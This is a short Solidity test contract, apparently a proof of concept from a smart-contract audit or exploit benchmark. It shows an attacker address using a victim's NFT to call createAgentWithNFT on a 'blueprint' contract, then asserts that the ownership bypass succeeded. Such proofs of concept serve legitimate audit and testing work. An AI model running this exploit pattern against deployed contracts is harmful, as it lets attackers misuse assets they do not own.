// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_485_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0x1111);
        address attacker = address(0x2222);
        nft.mint(victim, 1);

        bytes32 pid = keccak256("pid");
        string memory prop = "prop";
        string memory url = "url";

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            pid,
            prop,
            attacker,
            url,
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerUsesVictimNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment created"
        );
    }
}
